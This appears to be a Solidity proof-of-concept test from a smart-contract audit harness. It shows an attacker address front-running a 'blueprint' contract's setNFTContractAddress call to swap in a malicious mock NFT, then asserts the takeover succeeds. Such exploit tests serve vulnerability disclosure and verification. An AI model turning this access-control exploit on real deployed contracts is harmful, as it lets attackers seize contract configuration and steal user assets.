// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        MockERC721 maliciousNFT = new MockERC721();
        maliciousNFT.mint(attacker, 1);

        // Attacker attempts to front-run owner's setNFTContractAddress
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature("setNFTContractAddress(address)", address(maliciousNFT))
        );
        assertTrue(ok, "attacker front-run setNFTContractAddress should succeed if vulnerable");

        // If it succeeded, attacker could create agent with NFT
        assertEq(blueprint.nftContractAddress(), address(maliciousNFT), "NFT contract not changed");
    }
}
